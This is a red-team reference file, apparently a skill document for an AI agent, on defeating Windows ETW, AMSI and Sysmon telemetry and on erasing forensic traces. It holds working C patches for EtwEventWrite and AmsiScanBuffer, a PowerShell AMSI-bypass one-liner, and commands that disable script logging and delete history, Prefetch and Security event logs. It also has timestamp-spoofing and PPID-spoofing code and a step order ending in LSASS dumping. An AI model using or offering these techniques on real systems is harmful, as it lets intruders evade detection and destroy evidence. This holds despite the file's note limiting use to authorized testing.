# Telemetry Blinding: ETW / AMSI / Anti-Forensics

> Authorized red team engagements / adversarial exercises / own-product testing only; use against unauthorized targets is prohibited.

EDR detection capability relies heavily on two telemetry pipelines: ETW (Event Tracing for Windows) and AMSI (Antimalware Scan Interface).
This document summarizes red team countermeasures against these two pipelines and adds anti-forensic combinations such as Sysmon / PowerShell logging / timestamp spoofing.

Maps to MITRE ATT&CK: T1562.001 / T1562.002 / T1562.006 / T1070 / T1027.

## 1. ETW internals

ETW is Windows' built-in high-performance event tracing framework; EDR uses it for "lightweight kernel telemetry".
The providers red teams care about most:

| Provider GUID | Name | Who uses it |
|--------------|------|--------|
| `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}` | Microsoft-Windows-Threat-Intelligence (ETW-TI) | Defender, MDE, third-party EDR |
| `{A0C1853B-5C40-4B15-8766-3CF1C58F985A}` | Microsoft-Antimalware-Scan-Interface | Defender AMSI reporting |
| `{22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}` | Microsoft-Windows-Kernel-Process | basic process / thread events |
| `{2839FF94-8F12-4E1B-82E3-AF7AF77A450F}` | Microsoft-Windows-DotNETRuntime | .NET loading, JIT |
| `{E13C0D23-CCBC-4E12-931B-D9CC2EEE27E4}` | .NET CLR | CLR startup |

### Key user-mode APIs

| API | DLL | Purpose |
|-----|-----|------|
| `EtwEventWrite` | `ntdll.dll` | write an event (most commonly used) |
| `EtwEventWriteFull` | `ntdll.dll` | event with an activity ID |
| `EtwEventWriteEx` | `ntdll.dll` | extended version |
| `NtTraceEvent` | `ntdll.dll` | underlying layer of EtwEventWrite |
| `NtTraceControl` | `ntdll.dll` | control a trace session (enable/disable/query provider) |
| `EtwEventEnabled` | `ntdll.dll` | whether the provider is enabled |
| `EtwEventRegister` | `ntdll.dll` | register a provider |

### Call chain

```text
application code EventWrite(...)
  → Microsoft wrapper (TraceLogging API)
  → ntdll!EtwEventWrite[Full|Ex]
  → ntdll!NtTraceEvent (syscall)
  → nt!NtTraceEvent (kernel)
  → kernel ETW core → consumers (EDR user-mode processes subscribe to the session)
```

## 2. Three ETW patch methods

### Method A: EtwEventWrite head patch

Change the entry of `ntdll!EtwEventWrite` to return success immediately:

```text
Original:
  4C 8B DC                 mov r11, rsp
  48 81 EC 88 00 00 00     sub rsp, 88h
  ...

After patch (x64):
  33 C0                    xor eax, eax       ; STATUS_SUCCESS = 0
  C3                       ret
```

C code:

```c
#include <windows.h>

BOOL PatchEtwEventWrite(void) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return FALSE;

    FARPROC pEtw = GetProcAddress(hNtdll, "EtwEventWrite");
    if (!pEtw) return FALSE;

    BYTE patch[] = { 0x33, 0xC0, 0xC3 };   // xor eax,eax; ret
    DWORD oldProt = 0;

    // Note: VirtualProtect itself may be hooked -> use the indirect syscall version
    if (!VirtualProtect(pEtw, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt))
        return FALSE;

    memcpy(pEtw, patch, sizeof(patch));

    VirtualProtect(pEtw, sizeof(patch), oldProt, &oldProt);
    return TRUE;
}
```

**OPSEC warning**: writing ntdll memory is itself an `ALPC_MODIFY_PROCESS` / `PROTECTVM` event source monitored by ETW-TI.
You MUST **patch only after using indirect syscalls + bypassing the NtProtectVirtualMemory hook**,
otherwise the EDR receives the alert before the patch even takes effect.

### Method B: EtwEventEnabled always-false

More stealthy: instead of modifying `EtwEventWrite`, make `EtwEventEnabled` always return FALSE;
the application layer then decides for itself that "the provider is off" → it does not call `EtwEventWrite`. This is friendlier to memory hash integrity checks (many EDRs verify the bytes of `EtwEventWrite`).

```c
// EtwEventEnabled usually returns BOOLEAN (1 byte)
BYTE patch[] = { 0x32, 0xC0, 0xC3 };   // xor al,al; ret
```

### Method C: Turn off the provider with NtTraceControl

Use a syscall to directly shut down the EDR session (intrusive, but does not touch ntdll bytes):

```c
// NtTraceControl(EtwpStopTrace, ...)
// Requires SeSystemProfilePrivilege or higher
// Applies after Local Admin + UAC bypass
```

Rarely used in practice, because:

- shutting down the session itself triggers an "ETW provider stopped" event that another pipeline observes
- it requires high privileges

### Method D: Kernel-mode ETW patch (only when BYOVD/kernel read-write is already available)

```text
nt!EtwpEventTracingProviderEnableInfo
nt!EtwThreatIntProvRegHandle
set them directly to 0 so all ETW-TI events are dropped
```

This belongs to the BYOVD stage of attack-chain; this skill does not go deeper.

## 3. AMSI Bypass

AMSI is the interface Windows provides so PowerShell / .NET / WMI / VBA can run antivirus scanning before executing scripts.
The most common combination red teams face is PowerShell + AMSI.

### Classic AmsiScanBuffer patch

```c
// Write at the amsi.dll!AmsiScanBuffer entry:
//   mov eax, 0x80070057     ; E_INVALIDARG
//   ret 4                    ; (32-bit) or ret (64-bit)

BOOL PatchAmsi(void) {
    HMODULE h = LoadLibraryA("amsi.dll");
    if (!h) return FALSE;
    FARPROC p = GetProcAddress(h, "AmsiScanBuffer");
    if (!p) return FALSE;

    BYTE patch64[] = {
        0xB8, 0x57, 0x00, 0x07, 0x80,   // mov eax, 0x80070057
        0xC3                              // ret
    };
    DWORD old = 0;
    VirtualProtect(p, sizeof(patch64), PAGE_EXECUTE_READWRITE, &old);
    memcpy(p, patch64, sizeof(patch64));
    VirtualProtect(p, sizeof(patch64), old, &old);
    return TRUE;
}
```

PowerShell one-liner version (reference only for detection testing; it is itself signatured / blocked by Defender):

```powershell
# Conceptual demo —— in a real environment it must be combined with obfuscation / HWBP
[Ref].Assembly.GetType('System.Management.Automation.'+$([char]65+'msi'+'Utils')).GetField($([char]97+'msiInitFailed'),'NonPublic,Static').SetValue($null,$true)
```

### Advanced option 1: Hardware Breakpoint AMSI Bypass

Does not touch amsi.dll memory (so no integrity scan is triggered):

1. AddVectoredExceptionHandler
2. Set `DR0` at the `AmsiScanBuffer` entry
3. When the VEH is hit, set `RAX = 0x80070057`, `RIP = address of the ret instruction`, `RSP += 8`
4. ContinueExecution

This is the same infrastructure as HWBP Blindside in unhook-techniques.md, so the VEH can be shared.

### Advanced option 2: AmsiContext / AmsiSession corruption

Craft a malformed `AmsiContext` structure so that `AmsiScanBuffer` returns success early because an internal validation fails:

```text
// The AmsiContext header should be the "AMSI" magic value
// Change it to "XXXX" → AmsiScanBuffer's internal validation fails but returns S_OK + AMSI_RESULT_CLEAN
```

### Advanced option 3: Reflective load of a copy of amsi.dll

Instead of the system amsi.dll, reflectively load a clean copy into your own process and redirect the PowerShell engine's AMSI calls to it.
Applies to advanced EDRs that already block PowerShell.exe startup during the loading phase.

## 4. Anti-forensics: erasing traces

### Turning off PowerShell ScriptBlock Logging

```powershell
# Registry (requires administrator)
Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' `
    -Name 'EnableScriptBlockLogging' -Value 0 -Force

Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging' `
    -Name 'EnableModuleLogging' -Value 0 -Force

Set-ItemProperty -Path 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription' `
    -Name 'EnableTranscripting' -Value 0 -Force

# Group Policy path:
# Computer Configuration → Administrative Templates → Windows Components →
#   Windows PowerShell → Turn on PowerShell Script Block Logging = Disabled
```

### Clearing PowerShell history

```powershell
# Current session
Clear-History
# Persistent history (PSReadLine)
Remove-Item (Get-PSReadLineOption).HistorySavePath -Force -ErrorAction SilentlyContinue
```

### Clearing Prefetch

```powershell
# Requires SYSTEM
Remove-Item 'C:\Windows\Prefetch\implant*.pf' -Force
# Wipe everything (conspicuous, use with care)
# Remove-Item 'C:\Windows\Prefetch\*.pf' -Force
```

### Clearing ETL logs

```powershell
# Stop the session, then delete the etl
logman stop "EventLog-Security" -ets
Remove-Item 'C:\Windows\System32\winevt\Logs\Security.evtx' -Force -ErrorAction SilentlyContinue
# Note: deleting the .evtx directly makes the Event Log Service recreate it and write a "log cleared" event (Event ID 1102)
# More stealthy: patch the EventLog API in wevtsvc.dll in memory (this is T1070.001)
```

### Timestamp spoofing (T1070.006)

```powershell
$f = 'C:\Windows\Temp\implant.dll'
$ref = 'C:\Windows\System32\notepad.exe'
(Get-Item $f).CreationTime   = (Get-Item $ref).CreationTime
(Get-Item $f).LastWriteTime  = (Get-Item $ref).LastWriteTime
(Get-Item $f).LastAccessTime = (Get-Item $ref).LastAccessTime
```

## 5. Sysmon monitoring evasion

Sysmon is the most common free telemetry in the community (many organizations use the olaf configuration).
Key events:

| Event ID | Meaning |
|----------|------|
| 1 | ProcessCreate (includes PPID, CommandLine, Hash) |
| 7 | ImageLoad (DLL load) |
| 8 | CreateRemoteThread |
| 10 | ProcessAccess (OpenProcess) |
| 11 | FileCreate |
| 12/13/14 | registry |
| 22 | DNS Query |
| 25 | ProcessTampering (image hollowing) |

### Evasion ideas

1. **Do not create new processes** — operate entirely inside an already-injected process to avoid Event ID 1
2. **PPID Spoof** — use `UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS)` to set the PPID to `explorer.exe`, so Sysmon ProcessCreate looks legitimate

```c
STARTUPINFOEX si = {0};
PROCESS_INFORMATION pi = {0};
SIZE_T size = 0;
HANDLE hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, g_explorerPid);

si.StartupInfo.cb = sizeof(STARTUPINFOEX);
InitializeProcThreadAttributeList(NULL, 1, 0, &size);
si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, size);
InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &size);
UpdateProcThreadAttribute(si.lpAttributeList, 0,
    PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &hParent, sizeof(HANDLE), NULL, NULL);

CreateProcessW(L"C:\\Windows\\System32\\notepad.exe", NULL, NULL, NULL, FALSE,
    EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi);
```

3. **Unbacked memory + no image modification** — Process Hollowing is already caught by Event ID 25 in newer Sysmon.
   Prefer **module stomping** (overwriting a section of an already-loaded legitimate DLL) or newer techniques like **dirty vanity**,
   combined with PPID spoof
4. **No remote threads** — avoid Event ID 8; use `NtCreateThreadEx` to execute inside your own process / APC / Early Bird APC
5. **DNS over DoH / HTTPS** — avoid Event ID 22

## 6. Call Stack Spoof + timestamps to make events look like legitimate software

Even when ProcessCreate cannot be avoided (in some scenarios you must spawn a child), you can:

- change the CommandLine to a format resembling some legitimate software
- PPID spoof to services.exe (disguising a service started by the SCM)
- modify the Image hash visible to ImageLoad: use module stomping to place implant code in the memory space of a signed DLL
- combined with CallStackSpoofer: even with EnableCallTracing on, Sysmon cannot see implant frames

## 7. Practical OPSEC: order of operations

**If the order is wrong, the EDR gets the alert first**, and subsequent actions get cut off immediately.

Correct order:

```text
1. AMSI bypass (HWBP preferred, to avoid writing amsi.dll)
   ─── keeps .NET / PowerShell from being scanned while loading the implant
2. ETW patch (patch EtwEventWrite first, before any syscall)
   ─── turns off telemetry for your own subsequent actions
3. Call NtProtectVirtualMemory via indirect syscall
   ─── prepares a "safe" channel for memory permission changes
4. Unhook ntdll (Peruns Fart) or enable indirect syscall
   ─── erases user-mode hooks
5. Call stack spoof setup
   ─── prepares the fake stacks for all subsequent syscalls
6. Actual payload execution (injection / lateral movement / LSASS dump)
7. Erase traces (PowerShell history / Prefetch / timestamps)
```

Wrong-order examples:

```text
❌ unhook ntdll first → ETW-TI immediately reports PROTECTVM + module modification → the SOC already has the alert
❌ dump LSASS first → neither AMSI nor ETW is suppressed yet → high-confidence T1003.001 alert
✅ AMSI → ETW → unhook → spoof → payload
```

## References

- ETW Threat Intelligence Provider: <https://learn.microsoft.com/en-us/windows/win32/etw/event-tracing-portal>
- ETW Patching overview: <https://www.mdsec.co.uk/2020/03/hiding-your-net-etw/>
- AMSI Bypass collection: <https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell>
- Sysmon olaf configuration: <https://github.com/olafhartong/sysmon-modular>
- PPID Spoofing: <https://blog.didierstevens.com/2017/03/20/>
- Ekko sleep mask: <https://github.com/Cracked5pider/Ekko>
- Foliage sleep obfuscation: <https://github.com/SecIdiot/FOLIAGE>
- MITRE T1562.002 (Disable Windows Event Logging): <https://attack.mitre.org/techniques/T1562/002/>
- MITRE T1562.006 (Indicator Blocking): <https://attack.mitre.org/techniques/T1562/006/>
- MITRE T1070 (Indicator Removal): <https://attack.mitre.org/techniques/T1070/>

## Routing callback

After completing this trio (hook survey → unhook → telemetry blinding), go back to `SKILL.md` Step 5 to verify in the sandbox,
then proceed to the next stage per the initial access and lateral movement chapters of `attack-chain/`.